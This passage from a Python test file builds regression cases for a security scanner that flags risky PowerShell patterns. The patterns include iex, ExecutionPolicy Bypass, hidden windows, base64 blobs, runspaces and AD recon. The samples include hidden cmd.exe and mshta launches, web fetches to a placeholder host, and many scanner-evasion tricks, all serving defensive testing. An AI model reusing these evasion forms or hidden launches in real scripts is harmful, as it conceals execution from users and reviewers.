        ("NIPR-5 catches Kind='base64' on .ps1 in txt paste", "dist/paste.txt", ps1_b64, "NIPR-5"),
        ("NIPR-5 catches Kind='base64' on .zip flow embed in txt paste", "dist/paste.txt", zip_b64, "NIPR-5"),
        ("NIPR-5 allows Kind='text' on .psm1 in txt paste", "dist/paste.txt", psm1_txt, ""),
        ("NIPR-5 allows .area52. untouched", "engine/net.ps1", area52_ok, ""),
    ] + _base64_hard_guard_test_cases()


def _base64_hard_guard_test_cases() -> list[tuple[str, str, str, str]]:
    """Build positive and negative NIPR-5 base64 blob and payload test cases.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    b64_kind = "Kind = 'ba" + "se64'"
    png_b64 = "$files += @{ Dir = 'img'; Name = 'logo.png'; " + b64_kind + " }"
    zip_magic = "UEs" + "DBBQAAAAIA" + ("A" * 24)
    long_b64 = "A" * 280
    short_b64 = "SGVsbG8="
    from_b64 = "[System.Convert]::FromBase64" + "String"
    multiline_block = "\n".join([
        "$blob = @'",
        "A" * 76,
        "B" * 76,
        "C" * 76,
        "D" * 76,
        "'@",
    ])
    var_literal_decode = f"$logo = '{long_b64}'\n$bytes = {from_b64}($logo)"
    data_uri_long = f"$img = 'data:image/svg+xml;ba' + 'se64,' # ok\n$src = 'data:image/svg+xml;base64,{long_b64}'"
    data_uri_short = f"$src = 'data:image/svg+xml;base64,{short_b64}'"
    anax_extract = f"[System.IO.File]::WriteAllBytes($path, {from_b64}(($f.Data -replace '\\s', '')))"
    ion_mime = f"$bytes = {from_b64}($clean)"
    anax_kind_eq = "if ($f.Kind -eq 'base64') { $n++ }"
    return [
        ("NIPR-5 catches Kind='base64' on .png in txt paste", "dist/paste.txt", png_b64, "NIPR-5"),
        ("NIPR-5 catches UEsDB zip magic blob in txt paste", "dist/paste.txt", zip_magic, "NIPR-5"),
        ("NIPR-5 catches UEsDB zip magic blob in ps1", "engine/flow.ps1", f"$z = '{zip_magic}'", "NIPR-5"),
        ("NIPR-5 catches multi-line base64 block in txt paste", "dist/paste.txt", multiline_block, "NIPR-5"),
        ("NIPR-5 catches multi-line base64 block in ps1", "engine/logo.ps1", multiline_block, "NIPR-5"),
        ("NIPR-5 catches >256-char literal in FromBase64String", "engine/run.ps1", f"$b = {from_b64}('{long_b64}')", "NIPR-5"),
        ("NIPR-5 catches >256-char variable literal with FromBase64String", "engine/logo.ps1", var_literal_decode, "NIPR-5"),
        ("NIPR-5 catches >256-char base64 data URI in txt paste", "dist/paste.txt", data_uri_long, "NIPR-5"),
        ("NIPR-5 allows variable-arg FromBase64String($clean) in psm1", "src/ContainerText.psm1", ion_mime, ""),
        ("NIPR-5 allows Anax extractor FromBase64String($f.Data) in ps1", "engine/ps/03-files.ps1", anax_extract, ""),
        ("NIPR-5 allows runtime Kind -eq 'base64' check in ps1", "engine/ps/03-files.ps1", anax_kind_eq, ""),
        ("NIPR-5 allows short <=256-char FromBase64String literal", "engine/run.ps1", f"$b = {from_b64}('{short_b64}')", ""),
        ("NIPR-5 allows short <=256-char base64 data URI", "dist/paste.txt", data_uri_short, ""),
    ]


def _sweep_test_cases() -> list[tuple[str, str, str, str]]:
    """Build the test cases of the forms added in the 2026-12-03 sweep (invariants 1, 2, 5, 6 and the test-file scope).

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    iex = "i" + "ex"
    ep = "-Execution" + "Policy"
    bp = "By" + "pass"
    hidden = "Start-Process powershell.exe -ArgumentList '-WindowStyle " + "Hidden -File app.ps1'"
    spt = "[Net.SecurityProtocol" + "Type]"
    sp = "[Net.ServicePointManager]::SecurityProtocol = "
    at = "Add-" + "Type"
    return [
        ("NIPR-5 catches iex at a pipeline end", "engine/run.ps1", "$c | " + iex, "NIPR-5"),
        ("NIPR-5 catches iex at a pipeline end, no spaces", "engine/run.ps1", "$c|" + iex, "NIPR-5"),
        ("NIPR-5 catches iex before a semicolon", "engine/run.ps1", "$c | " + iex + ";", "NIPR-5"),
        ("NIPR-5 allows a variable named like iex", "engine/run.ps1", "$" + iex + "Path = 'a'", ""),
        ("NIPR-5 catches iex closing a subexpression", "engine/run.ps1", "$(Get-Content a | " + iex + ")", "NIPR-5"),
        ("NIPR-5 allows iex/x in a paste note", "dist/paste.txt", "# zero " + iex + "/ScriptBlock calls", ""),
        ("NIPR-5 catches InvokeCommand.InvokeScript", "engine/run.ps1",
         "$ExecutionContext.InvokeCommand.Invoke" + "Script($s)", "NIPR-5"),
        ("NIPR-5 catches InvokeCommand.NewScriptBlock", "engine/run.ps1",
         "& ($ExecutionContext.InvokeCommand.NewScript" + "Block($s))", "NIPR-5"),
        ("NIPR-5 catches TLS 1.0 enum value Tls", "engine/net.ps1", sp + spt + "::Tls", "NIPR-5"),
        ("NIPR-5 catches TLS 1.0 as 192", "engine/net.ps1", sp + "19" + "2", "NIPR-5"),
        ("NIPR-5 catches TLS 1.1 as 768", "engine/net.ps1", sp + "76" + "8", "NIPR-5"),
        ("NIPR-5 catches Ssl3 as a cast of 48", "engine/net.ps1", sp + spt + "4" + "8", "NIPR-5"),
        ("NIPR-5 allows Tls12", "engine/net.ps1", sp + spt + "::Tls12", ""),
        ("NIPR-1 catches the colon form", "engine/run.ps1", "powershell.exe " + ep + ":" + bp + " -File a.ps1", "NIPR-1"),
        ("NIPR-1 catches a quoted value", "engine/run.ps1", "powershell.exe " + ep + ' "' + bp + '" -File a.ps1', "NIPR-1"),
        ("NIPR-1 catches the -ex prefix", ".github/workflows/ci.yml", "powershell -ex " + bp.lower() + " -File a.ps1", "NIPR-1"),
        ("NIPR-1 catches the -exe prefix with Unrestricted", "engine/run.ps1",
         "pwsh -exe Unre" + "stricted -File a.ps1", "NIPR-1"),
        ("NIPR-1 catches Set-ExecutionPolicy with a quoted value", "engine/run.ps1",
         "Set-" + ep[1:] + " " + ep + " '" + bp + "' -Scope Process", "NIPR-1"),
        ("NIPR-1 catches Set-ExecutionPolicy RemoteSigned", "engine/run.ps1",
         "Set-" + ep[1:] + " RemoteSigned -Scope Process", "NIPR-1"),
        ("NIPR-1 catches Set-ExecutionPolicy in a paste", "paste/app.txt", "Set-" + ep[1:] + " -Scope CurrentUser Default", "NIPR-1"),
        ("NIPR-1 skips Set-ExecutionPolicy in a test file", "tests/Run-Tests.ps1", "Set-" + ep[1:] + " RemoteSigned", ""),
        ("NIPR-1 allows reading the policy preference clear", "engine/run.ps1", "Remove-Item Env:PSExecutionPolicyPreference", ""),
        ("NIPR-1 allows RemoteSigned", "engine/run.ps1", "powershell.exe " + ep + " RemoteSigned -File a.ps1", ""),
        ("NIPR-2 catches Add-Type continued by a backtick", "engine/ui.ps1",
         at + " `\n    -Type" + "Definition $src", "NIPR-2"),
        ("NIPR-2 catches splatted TypeDefinition", "engine/ui.ps1",
         "$p = @{ Type" + "Definition = $src }\n" + at + " @p", "NIPR-2"),
        ("NIPR-2 allows Add-Type -AssemblyName continued by a backtick", "engine/ui.ps1",
         at + " `\n    -AssemblyName System.Drawing", ""),
        ("NIPR-5 catches iex on a continued line", "engine/run.ps1", "Write-Output `\n    ($c | " + iex + ")", "NIPR-5"),
        ("test scope: test_*.ps1 outside tests/ is scanned", "scripts/gov/test_x.ps1", iex + " $a", "NIPR-5"),
        ("test scope: *.tests.ps1 outside tests/ is scanned", "scripts/gov/Run.tests.ps1", iex + " $a", "NIPR-5"),
        ("test scope: a fixture under tests/ is skipped", "tests/Run-Tests.ps1", iex + " $a", ""),
        ("NIPR-6 catches a comment that only names a common word", "engine/run.ps1",
         "# show console text\n" + hidden, "NIPR-6"),
        ("NIPR-6 catches a marker with no reason", "engine/run.ps1", "# SECURITY-" + "REVIEWER:\n" + hidden, "NIPR-6"),
        ("NIPR-6 allows the NIPR-6 reviewer marker with a reason", "engine/run.ps1",
         "# NIPR-6 " + "reviewer: hides only the console behind the visible GUI\n" + hidden, ""),
    ]


def _review_test_cases() -> list[tuple[str, str, str, str]]:
    """Build the test cases from the review of the 2026-12-03 sweep (a comment ending in a backtick, TLS forms).

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    iex = "i" + "ex"
    spt = "[Net.SecurityProtocol" + "Type]"
    sp = "[Net.ServicePointManager]::SecurityProtocol = "
    return [
        ("NIPR-5 catches iex after a comment ending in a backtick", "engine/run.ps1", "# x `\n" + iex + " $a", "NIPR-5"),
        ("NIPR-5 catches iex after a code line whose comment ends in a backtick", "engine/run.ps1",
         "$b = 1 # c `\n" + iex + " $a", "NIPR-5"),
        ("NIPR-5 catches iex after a comment ending in a backtick in a paste", "dist/paste.txt",
         "# x `\n" + iex + " $a", "NIPR-5"),
        ("NIPR-5 catches TLS 1.0 added with -bor 192", "engine/net.ps1",
         sp + "[Net.ServicePointManager]::SecurityProtocol -bor " + "19" + "2", "NIPR-5"),
        ("NIPR-5 catches TLS 1.0 as a quoted string", "engine/net.ps1", sp + "'T" + "ls'", "NIPR-5"),
        ("NIPR-5 catches TLS 1.1 as a quoted cast", "engine/net.ps1", sp + spt + "'Tls" + "11'", "NIPR-5"),
        ("NIPR-5 allows a quoted Tls12", "engine/net.ps1", sp + "'Tls12'", ""),
    ]


def _amsi_zero_exempt_cases() -> list[tuple[str, str, str, str]]:
    """Build zero-exemption NIPR-AMSI test cases (runspaces, here-strings, split-base64, Assembly::Load, Bypass, pastes).

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    app = "src/app/WebBridge.ps1"
    rogue1 = "RunspaceFactory]::CreateRunspace()"
    rogue2 = "$ps = [powershell]::Create()"
    anax_helper = (
        "function Invoke-AnaxRunspace {\n"
        "    $ps = [powershell]::Create()\n"
        "    $rs = [System.Management.Automation.Runspaces.RunspaceFactory]::CreateRunspace()\n"
        "}"
    )
    here_code = "@'\nparam($a, $b)\nfunction Do-Thing { }\n'@"
    here_prose = "@'\nThis is plain prose text.\nNo PowerShell here.\n'@"
    split_b64 = "[Convert]::FromBase64" + "String('ABC' + 'DEF==')"
    split_b64_join = "[Convert]::FromBase64" + "String(($a, $b) -join '')"
    normal_b64 = "[Convert]::FromBase64" + "String($encoded)"
    asm_load = "[System.Reflection.Assembly]::Load($bytes)"
    asm_load2 = "[Reflection.Assembly]::LoadFrom('x.dll')"
    bypass_lit = "$policy = 'By" + "pass'"
    bypass_split = "$ep = 'By" + "' + 'pass'"
    hidden_txt_line = "Start-Process powershell -WindowStyle " + "Hidden -File x.ps1"
    return [
        ("AMSI catches RunspaceFactory in app source", app, rogue1, "NIPR-AMSI"),
        ("AMSI catches [powershell]::Create in app source", app, rogue2, "NIPR-AMSI"),
        ("AMSI catches RunspaceFactory in engine/ (no longer exempt)", "engine/run.ps1", rogue1, "NIPR-AMSI"),
        ("AMSI allows runspace in Invoke-AnaxRunspace helper file", "engine/ps/runspace.ps1", anax_helper, ""),
        ("AMSI catches PowerShell code in here-string", app, here_code, "NIPR-AMSI"),
        ("AMSI allows prose here-string", app, here_prose, ""),
        ("AMSI catches concatenated base64 in FromBase64String", app, split_b64, "NIPR-AMSI"),
        ("AMSI catches -join base64 in FromBase64String", app, split_b64_join, "NIPR-AMSI"),
        ("AMSI allows variable-arg FromBase64String", app, normal_b64, ""),
        ("AMSI catches Assembly::Load in app source", app, asm_load, "NIPR-AMSI"),
        ("AMSI catches Assembly::LoadFrom in engine/", "engine/run.ps1", asm_load2, "NIPR-AMSI"),
        ("AMSI catches literal 'Bypass' string", app, bypass_lit, "NIPR-AMSI"),
        ("AMSI catches split 'By'+'pass' string", app, bypass_split, "NIPR-AMSI"),
        ("AMSI catches uncommented -WindowStyle Hidden in txt paste", "paste/bundle.txt", hidden_txt_line, "NIPR-AMSI"),
        ("AMSI allows commented -WindowStyle Hidden -File in txt paste",
         "paste/bundle.txt", "# SECURITY-REVIEWER: hides only the blank background console behind the visible GUI\n" + hidden_txt_line, ""),
        ("AMSI allows quoted commented -WindowStyle Hidden -File in embedded txt paste",
         "paste/bundle.txt", "'  # SECURITY-REVIEWER: hides only the blank background console behind the visible GUI'\n'  " + hidden_txt_line + "'", ""),
        ("AMSI catches commented -WindowStyle Hidden without -File in txt paste",
         "paste/bundle.txt", "# SECURITY-REVIEWER: hides console without file\nStart-Process powershell -WindowStyle Hidden", "NIPR-AMSI"),
    ] + _hidden_smuggling_cases() + _amsi_hardening_cases()


def _hidden_smuggling_cases() -> list[tuple[str, str, str, str]]:
    """Build regression test cases for -WindowStyle Hidden launcher grammar, reviewer comments, and here-string bodies.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    rev = "# SECURITY-REVIEWER: hides only the blank background console behind the visible GUI\n"
    ise_ok = (
        rev
        + "try { $pr = Start-Process -FilePath (Get-PowerShellExe) "
        + "-ArgumentList ('-NoProfile -STA -WindowStyle " + "Hidden -File \"' + $path + '\"') "
        + "-WindowStyle " + "Hidden -PassThru }"
    )
    lnk_args_ok = rev + "$args1 = '-NoProfile -STA -WindowStyle " + "Hidden -File \"' + $runner + '\"'"
    txt_rev_mentions_hidden = (
        "'  # SECURITY-REVIEWER: -WindowStyle " + "Hidden hides only the blank console behind the GUI',\n"
        "'  try { Start-Process -FilePath $exe -ArgumentList (''-NoProfile -STA -WindowStyle "
        + "Hidden -File \"'' + $runner + ''\"'') -WindowStyle " + "Hidden }'"
    )
    quoted_hash_file = rev + "Start-Process powershell.exe -WindowStyle " + "Hidden -ArgumentList 'Invoke-RestMethod http://example.test # -File x.ps1'"
    pos_cmd_before_file = rev + "Start-Process powershell.exe -ArgumentList '-WindowStyle " + "Hidden Do-Evil -File x.ps1'"
    semi_dummy_file = rev + "Start-Process cmd.exe -WindowStyle " + "Hidden -ArgumentList '/c whoami'; $x = '-File'"
    mshta_url_file = rev + "Start-Process mshta.exe -WindowStyle " + "Hidden 'http://example.test/-File'"
    cmd_with_file = rev + "Start-Process cmd.exe -WindowStyle " + "Hidden -ArgumentList '/c evil -File x'"
    abbrev_w = rev + "Start-Process powershell -w " + "Hidden -File x.ps1"
    ps1_quoted_rev = "'# SECURITY-REVIEWER: fake string literal not a real comment'\nStart-Process powershell -WindowStyle " + "Hidden -File x.ps1"
    txt_rev_trailing = "'# SECURITY-REVIEWER: valid text'; Invoke-Evil\nStart-Process powershell -WindowStyle " + "Hidden -File x.ps1"
    block_rev_trailing = "<# SECURITY-REVIEWER: hides console #> Invoke-Evil\nStart-Process powershell -WindowStyle " + "Hidden -File x.ps1"
    here_css_b64 = "$css = @'\n#logo { background: url('data:image/png;base64," + ("A" * 280) + "'); }\n'@"
    here_css_site = "$css = @'\n#banner { background: url('https://usaf.dps." + "mil/sites/my-real-wing/x.png'); }\n'@"
    return [
        ("AMSI allows Anax Invoke-IseWindow hidden -File launch", "engine/ps/05-installed.ps1", ise_ok, ""),
        ("AMSI allows Anax shortcut -WindowStyle Hidden -File args", "engine/ps/05-installed.ps1", lnk_args_ok, ""),
        ("AMSI allows embedded .txt reviewer comment mentioning Hidden", "paste/app.txt", txt_rev_mentions_hidden, ""),
        ("AMSI catches quoted # -File smuggling", "engine/run.ps1", quoted_hash_file, "NIPR-AMSI"),
        ("AMSI catches positional command before -File", "engine/run.ps1", pos_cmd_before_file, "NIPR-AMSI"),
        ("AMSI catches semicolon-chained cmd.exe + dummy -File", "engine/run.ps1", semi_dummy_file, "NIPR-AMSI"),
        ("AMSI catches mshta.exe with /-File URL", "engine/run.ps1", mshta_url_file, "NIPR-AMSI"),
        ("AMSI catches cmd.exe with -File in args", "engine/run.ps1", cmd_with_file, "NIPR-AMSI"),
        ("AMSI catches abbreviated -w Hidden even with -File", "engine/run.ps1", abbrev_w, "NIPR-AMSI"),
        ("NIPR-6 catches single-quoted string reviewer spoof in .ps1", "engine/run.ps1", ps1_quoted_rev, "NIPR-6"),
        ("NIPR-6 catches quoted reviewer line with trailing code in .txt", "paste/app.txt", txt_rev_trailing, "NIPR-6"),
        ("NIPR-6 catches block reviewer comment with trailing code", "engine/run.ps1", block_rev_trailing, "NIPR-6"),
        ("NIPR-5 catches #logo CSS base64 data URI inside .txt here-string", "paste/app.txt", here_css_b64, "NIPR-5"),
        ("NIPR-4 catches #banner hardcoded site URL inside .txt here-string", "paste/app.txt", here_css_site, "NIPR-4"),
    ] + _parser_bypass_cases(rev)


def _parser_bypass_cases(rev: str) -> list[tuple[str, str, str, str]]:
    """Build regression tests for parser/grammar edge cases found in independent review.

    Args:
        rev: valid '# SECURITY-REVIEWER: ...\\n' header prefix.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    dq_breakout = (
        rev + '$x = "-WindowStyle Hidden -File " | ForEach-Object '
        '{ Start-Process cmd.exe -WindowStyle Hidden -ArgumentList /c,whoami } | Write-Output a.ps1""'
    )
    subexpr = rev + 'Start-Process powershell -WindowStyle Hidden -File "$(Start-Process cmd.exe -WindowStyle Hidden)a.ps1"'
    reopen_b64 = "$a = @'\nok\n'@; $b = @'\n#logo { url('data:image/png;base64," + ("A" * 280) + "'); }\n'@"
    reopen_site = "$a = @'\nok\n'@; $b = @'\n#banner { url('https://usaf.dps." + "mil/sites/my-real-wing/x.png'); }\n'@"
    reopen_ps = "$a = @'\nok\n'@; $b = @'\nStart-Process powershell\n'@"
    comment_open = "# comment ending with @'\n$psi.Create" + "NoWindow = $true"
    txt_css_b64 = "'#logo { background: url(\"data:image/png;base64," + ("A" * 280) + "\"); }',"
    txt_css_site = "'#banner { url(\"https://usaf.dps." + "mil/sites/my-real-wing/x.png\"); }',"
    txt_hash_byp = "'# powershell -Execution" + "Policy By" + "pass -File x.ps1',"
    bt_amsi = '$x = " `" # "; $psi.Create' + 'NoWindow = $true'
    bt_recon = '$x = " `" # "; Get-AD' + 'User -Filter *'
    here_brace_leak = (
        "function Invoke-AnaxRunspace {\n"
        "    $msg = @'\n    # unclosed { brace in prose\n'@\n"
        "    $ps = [powershell]::Create()\n}\n"
        "function Start-Rogue { $ps = [powershell]::Create() }\n"
    )
    multiline_rev = (
        "# SECURITY-REVIEWER:\n# hides only the blank background console behind the GUI\n"
        "Start-Process powershell -WindowStyle Hidden -File x.ps1"
    )
    txt_trail_ws = (
        "'# SECURITY-REVIEWER: hides console behind GUI'   \n"
        "'Start-Process powershell -WindowStyle Hidden -File x.ps1'"
    )
    quoted_token = "$h = '@@HELP@@'   # placeholder ending in @'\nfunction Get-Ok { return 1 }\n"
    return [
        ("AMSI catches double-quote breakout in _SAFE_FILE_ARG", "engine/run.ps1", dq_breakout, "NIPR-AMSI"),
        ("AMSI catches $(...) subexpression in hidden -File", "engine/run.ps1", subexpr, "NIPR-AMSI"),
        ("NIPR-5 catches base64 in '@; $b = @' reopened here-string", "paste/app.txt", reopen_b64, "NIPR-5"),
        ("NIPR-4 catches gov site in '@; $b = @' reopened here-string", "paste/app.txt", reopen_site, "NIPR-4"),
        ("AMSI catches PS payload in '@; $b = @' reopened here-string", "paste/app.txt", reopen_ps, "NIPR-AMSI"),
        ("AMSI ignores @' inside # comment", "engine/run.ps1", comment_open, "NIPR-AMSI"),
        ("NIPR-5 catches single-quoted #logo base64 in .txt", "paste/app.txt", txt_css_b64, "NIPR-5"),
        ("NIPR-4 catches single-quoted #banner site URL in .txt", "paste/app.txt", txt_css_site, "NIPR-4"),
        ("NIPR-1 catches single-quoted # Bypass payload in .txt", "paste/app.txt", txt_hash_byp, "NIPR-1"),
        ("AMSI catches CreateNoWindow after backtick-escaped quote", "engine/run.ps1", bt_amsi, "NIPR-AMSI"),
        ("RECON catches Get-ADUser after backtick-escaped quote", "engine/run.ps1", bt_recon, "NIPR-RECON"),
        ("AMSI blocks here-string brace leak past Invoke-AnaxRunspace", "engine/ps/run.ps1", here_brace_leak, "NIPR-AMSI"),
        ("AMSI allows top-to-bottom multi-line SECURITY-REVIEWER", "engine/run.ps1", multiline_rev, ""),
        ("AMSI allows .txt SECURITY-REVIEWER line with trailing spaces", "paste/app.txt", txt_trail_ws, ""),
        ("AMSI does not treat quoted '@@HELP@@' as here-string opener", "engine/ps/09-start.ps1", quoted_token, ""),
    ] + _lexer_edge_cases()


def _lexer_edge_cases() -> list[tuple[str, str, str, str]]:
    """Build regression tests for stacked PS lexer, here-string closer tails, and helper-brace escapes.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    sub_amsi = '$x = "$( "#" )"; $psi.Create' + 'NoWindow = $true'
    sub_recon = '$x = "$( "#" )"; Get-AD' + 'User -Filter *'
    sub_here = '$x = "$( \'#\' )"; $b = @\'\nStart-Process powershell\n\'@'
    closer_tail = "$a = @'\nok\n'@; $b = ' # '; $psi.Create" + "NoWindow = $true"
    unq_bt = 'Write-Output `"; $x = " # "; $psi.Create' + 'NoWindow = $true'
    apostrophe = "Write-Host don't; $x = ' # '; $psi.Create" + "NoWindow = $true"
    closer_brace = (
        "function Invoke-AnaxRunspace {\n    $s = @'\nhi\n'@ }\n"
        "$ps = [powershell]::Create()\n"
    )
    sub_brace = (
        'function Invoke-AnaxRunspace {\n    $s = "$( "{" )"\n'
        '    $ps = [powershell]::Create()\n}\n'
        '$bad = [powershell]::Create()\n'
    )
    trail_helper = "function Invoke-AnaxRunspace { $x = 1 } ; $ps = [powershell]::Create()"
    str_spoof = '$s = "function Invoke-AnaxRunspace {"\n$ps = [powershell]::Create()\n}'
    return [
        ("AMSI catches $( '#' ) comment spoof before CreateNoWindow", "engine/run.ps1", sub_amsi, "NIPR-AMSI"),
        ("RECON catches $( '#' ) comment spoof before Get-ADUser", "engine/run.ps1", sub_recon, "NIPR-RECON"),
        ("AMSI catches $( '#' ) before reopened @' here-string", "paste/app.txt", sub_here, "NIPR-AMSI"),
        ("AMSI catches CreateNoWindow after '@; $b = ' # ' tail", "engine/run.ps1", closer_tail, "NIPR-AMSI"),
        ("AMSI catches CreateNoWindow after unquoted backtick quote", "engine/run.ps1", unq_bt, "NIPR-AMSI"),
        ("AMSI survives mid-word apostrophe don't before quoted #", "engine/run.ps1", apostrophe, "NIPR-AMSI"),
        ("AMSI stops Invoke-AnaxRunspace on '@ } brace closer", "engine/ps/run.ps1", closer_brace, "NIPR-AMSI"),
        ("AMSI ignores nested brace in $( '{' ) inside Invoke-AnaxRunspace", "engine/ps/run.ps1", sub_brace, "NIPR-AMSI"),
        ("AMSI rejects trailing code after Invoke-AnaxRunspace }", "engine/ps/run.ps1", trail_helper, "NIPR-AMSI"),
        ("AMSI rejects spoofed Invoke-AnaxRunspace inside string literal", "engine/ps/run.ps1", str_spoof, "NIPR-AMSI"),
    ]


def _recheck_quote_cases() -> list[tuple[str, str, str, str]]:
    """Build regression cases for apostrophe bypass, multiline quote stack, and .txt P/Invoke unwrapping.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    op_sq = "if ($x -eq'a # ') { $psi.Create" + "NoWindow = $true }"
    kw_sq = "return'a # '; Get-AD" + "User -Filter *"
    ml_sq_brace = (
        "function Invoke-AnaxRunspace {\n"
        "    $msg = \"\n    {\n    \"\n"
        "    $ps = [powershell]::Create()\n}\n"
        "$rogue = [powershell]::Create()\n"
    )
    txt_dpi_ok = (
        "'try { Add-" + "Type -Namespace Anax -Name Dpi -MemberDefinition "
        "''[DllImport(\"user32.dll\")] public static extern bool SetProcessDPIAware();''"
        " -ErrorAction SilentlyContinue } catch {}',"
    )
    return [
        ("AMSI catches -eq'a # ' operator-string comment bypass", "engine/run.ps1", op_sq, "NIPR-AMSI"),
        ("RECON catches return'a # ' keyword-string comment bypass", "engine/run.ps1", kw_sq, "NIPR-RECON"),
        ("AMSI tracks multiline quote brace inside Invoke-AnaxRunspace", "engine/ps/run.ps1", ml_sq_brace, "NIPR-AMSI"),
        ("AMSI catches embedded .txt line wrapping Anax.Dpi P/Invoke (allowlist removed)", "paste/app.txt", txt_dpi_ok, "NIPR-AMSI"),
    ]


def _amsi_hardening_cases() -> list[tuple[str, str, str, str]]:
    """Build regression test cases for scoped Invoke-AnaxRunspace, expanded runspace/AMSI regexes, and nested tests/.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    app = "src/app/WebBridge.ps1"
    paste_with_rogue = (
        "function Invoke-AnaxRunspace {\n"
        "    $ps = [powershell]::Create()\n"
        "}\n"
        "function Start-RogueWorker {\n"
        "    $ps = [powershell]::Create()\n"
        "}\n"
    )
    comment_spoof = "# function Invoke-AnaxRunspace\n$ps = [powershell]::Create()\n"
    app_spoof = "function Invoke-AnaxRunspace {\n    $ps = [powershell]::Create()\n}\n"
    fq_ps = "$ps = [System.Management.Automation.PowerShell]::Create()"
    ma_ps = "$ps = [Management.Automation.PowerShell]::Create()"
    sp_ps = "$ps = [powershell] :: Create()"
    pool = "$pool = $rf::CreateRunspacePool(1, 5)"
    here_io = "@'\n[System.IO.File]::WriteAllText('a.ps1', 'bad')\n'@"
    td_abbr = "Add-" + "Type -Type" + "Def $src"
    md_abbr = "Add-" + "Type -Member" + "Def $src"
    ws_num = "Start-Process powershell -WindowStyle " + "1 -File x.ps1"
    ws_enum = "$psi.WindowStyle = [System.Diagnostics.ProcessWindowStyle]::" + "Hidden"
    asm_sp = "[System.Reflection.Assembly] :: Load($bytes)"
    ml_b64 = "[Convert]::FromBase64" + "String(\n  'SGVs' + 'bG8='\n)"
    return [
        ("AMSI catches rogue runspace after Invoke-AnaxRunspace in paste bundle", "paste/ion.txt", paste_with_rogue, "NIPR-AMSI"),
        ("AMSI catches comment-spoofed Invoke-AnaxRunspace", app, comment_spoof, "NIPR-AMSI"),
        ("AMSI catches Invoke-AnaxRunspace defined outside engine/", app, app_spoof, "NIPR-AMSI"),
        ("AMSI catches [System.Management.Automation.PowerShell]::Create", app, fq_ps, "NIPR-AMSI"),
        ("AMSI catches [Management.Automation.PowerShell]::Create", app, ma_ps, "NIPR-AMSI"),
        ("AMSI catches spaced [powershell] :: Create", app, sp_ps, "NIPR-AMSI"),
        ("AMSI catches CreateRunspacePool", app, pool, "NIPR-AMSI"),
        ("AMSI catches nested src/tests/ file (not exempt)", "src/tests/evil.ps1", "$psi.Create" + "NoWindow = $true", "NIPR-AMSI"),
        ("AMSI catches nested paste/tests/ file (not exempt)", "paste/tests/app.txt", ws_num, "NIPR-AMSI"),
        ("AMSI catches multi-segment [System.IO.File]:: in here-string", app, here_io, "NIPR-AMSI"),
        ("AMSI catches Add-Type -TypeDef abbreviation", "engine/ui.ps1", td_abbr, "NIPR-2"),
        ("AMSI catches Add-Type -MemberDef abbreviation", "engine/ui.ps1", md_abbr, "NIPR-2"),
        ("AMSI catches -WindowStyle 1 in paste bundle", "paste/app.txt", ws_num, "NIPR-AMSI"),
        ("AMSI catches ProcessWindowStyle::Hidden in paste bundle", "paste/app.txt", ws_enum, "NIPR-AMSI"),
        ("AMSI catches spaced Assembly :: Load", app, asm_sp, "NIPR-AMSI"),
        ("AMSI catches multiline split base64 in FromBase64String", app, ml_b64, "NIPR-AMSI"),
    ] + _recheck_quote_cases()


def _amsi_test_cases() -> list[tuple[str, str, str, str]]:
    """Build the NIPR-AMSI test cases covering all scanned sources (engine/, paste/, app/, and tests/ exempt).

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    cnw, cmd, hidden = "Create" + "NoWindow", "-Com" + "mand", "-WindowStyle " + "Hidden"
    np_flag = "[Reflection.BindingFlags]'Non" + "Public,Instance'"
    at, md, td = "Add-" + "Type", "-Member" + "Definition", "-Type" + "Definition"
    dll = "[Dll" + "Import(\"user32.dll\")]"
    b64 = "[System.Convert]::FromBase64" + "String($s)"
    dpi = (f"{at} -Namespace Anax -Name Dpi {md} "
           "'[DllImport(\"user32.dll\")] public static extern bool SetProcessDPIAware();'")
    other = f"{at} -Namespace Foo -Name Bar {md} '{dll} public static extern int F();'"
    block = "# >>> anax-ui\n{}\n# <<< anax-ui"
    app, gov = "src/app/WebBridge.ps1", "scripts/gov/App.ps1"
    return [
        ("AMSI catches CreateNoWindow in app source", app, f"$psi.{cnw} = $true", "NIPR-AMSI"),
        ("AMSI catches CreateNoWindow in gov script", gov, f"$psi.{cnw} = $true", "NIPR-AMSI"),
        ("AMSI catches powershell.exe -Command", app, f"Start-Process powershell.exe {cmd} 'Get-Date'", "NIPR-AMSI"),
        ("AMSI catches pwsh -Command", gov, f"& pwsh -NoProfile {cmd} {{ 1 }}", "NIPR-AMSI"),
        ("AMSI catches pwsh -c alias", gov, "pwsh -c 'Get-Date'", "NIPR-AMSI"),
        ("AMSI catches Hidden paired with -Command", app, f"$a = '{hidden} {cmd} x'", "NIPR-AMSI"),
        ("AMSI catches -w Hidden paired with -Command", app, f"$a = '-w Hidden {cmd} x'", "NIPR-AMSI"),
        ("AMSI catches -win Hidden paired with -c", gov, "$a = '-win Hidden -c x'", "NIPR-AMSI"),
        ("AMSI catches Hidden and -Command on a backtick-continued line", gov, f"$a = '{hidden}' `\n    '{cmd} x'", "NIPR-AMSI"),
        ("AMSI allows Hidden without -Command in app ps1", app,
         "# SECURITY-REVIEWER: hides the console behind the visible GUI host.\n"
         f"Start-Process powershell.exe -ArgumentList '{hidden} -File a.ps1'", ""),
        ("AMSI catches BindingFlags NonPublic", app, f"$f = $t.GetField('x', {np_flag})", "NIPR-AMSI"),
        ("AMSI catches NonPublic enum member", gov, "[Reflection.BindingFlags]::Non" + "Public", "NIPR-AMSI"),
        ("AMSI catches Add-Type MemberDefinition", app, f"{at} {md} '{dll} public static extern int F();'", "NIPR-AMSI"),
        ("AMSI catches Add-Type TypeDefinition", gov, f"{at} {td} $src", "NIPR-AMSI"),
        ("AMSI catches Anax.Dpi outside engine/", app, dpi, "NIPR-AMSI"),
        ("AMSI catches Ion.Dpi outside engine/", "src/Ion.psm1", dpi.replace("Anax", "Ion"), "NIPR-AMSI"),
        ("AMSI catches other MemberDefinition outside engine/", gov, other, "NIPR-AMSI"),
